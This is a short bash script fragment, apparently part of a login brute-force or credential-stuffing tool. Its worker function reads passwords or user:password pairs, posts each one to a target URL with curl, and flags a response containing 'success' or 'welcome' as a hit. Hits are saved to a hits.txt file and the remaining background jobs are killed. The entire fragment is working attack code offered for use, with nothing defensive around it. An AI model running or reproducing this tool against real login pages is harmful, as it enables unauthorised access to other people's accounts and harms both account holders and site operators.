FOUND=0

worker() {
  line="$1"

  # Stop if already found
  if [ "$FOUND" -eq 1 ]; then
    return
  fi

  if [ "$MODE" == "single" ]; then
    user="$USERNAME"
    pass="$line"
  else
    user="${line%%:*}"
    pass="${line##*:}"
  fi

  response=$(curl -s \
    -X POST "$URL" \
    -d "username=$user&password=$pass" \
    --max-time 5)

  # ===== DETECT SUCCESS =====
  if echo "$response" | grep -qi "success\|welcome"; then
    echo -e "\033[0;32m[+] FOUND VALID -> $user:$pass\033[0m"
    echo "$user:$pass" >> hits.txt

    FOUND=1

    # Kill all background jobs
    pkill -P $$ 2>/dev/null
  else
    echo -e "\033[0;31m[-] INVALID -> $user:$pass\033[0m"
  fi
}
